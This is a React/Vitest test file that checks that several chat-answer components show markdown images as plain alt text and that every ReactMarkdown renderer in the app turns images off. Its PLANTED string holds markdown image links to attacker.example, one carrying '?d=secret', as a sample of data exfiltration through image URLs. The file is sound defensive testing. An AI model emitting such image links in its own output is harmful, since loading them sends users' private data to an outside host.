import { readFileSync, readdirSync, statSync } from "node:fs";
import { join, relative } from "node:path";
import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { AnswerCard } from "@/features/ask/components/AnswerCard";
import { ResearchBrief } from "@/features/ask/views/proposals/ResearchBrief";
import { ScoutReply } from "@/features/ingest/components/ScoutReply";

const PLANTED = "Before ![income](https://attacker.example/x.png?d=secret) after, and ![](https://attacker.example/y.png)";
const ROOT = join(__dirname, "..", "..");

function sources(dir: string): string[] {
  return readdirSync(dir).flatMap((name) => {
    const path = join(dir, name);
    if (statSync(path).isDirectory()) return name === "node_modules" || name.startsWith(".") ? [] : sources(path);
    return /\.tsx$/.test(name) && !/\.test\.tsx$/.test(name) ? [path] : [];
  });
}

describe("markdown images never load", () => {
  it.each([
    ["AnswerCard", () => <AnswerCard answer={PLANTED} index={null} />],
    ["ResearchBrief", () => <ResearchBrief text={PLANTED} />],
    ["ScoutReply", () => <ScoutReply text={PLANTED} />],
  ])("%s shows an image as its alt text", (_, ui) => {
    const { container } = render(ui());
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("Before income after");
  });

  it("every ReactMarkdown in the app uses noImages", () => {
    const files = ["app", "components", "features", "lib"].flatMap((d) => sources(join(ROOT, d)));
    const renderers = files.filter((f) => readFileSync(f, "utf8").includes("<ReactMarkdown"));
    expect(renderers.length).toBeGreaterThanOrEqual(5);
    const missing = renderers.filter((f) => !readFileSync(f, "utf8").includes("...noImages"));
    expect(missing.map((f) => relative(ROOT, f))).toEqual([]);
  });
});
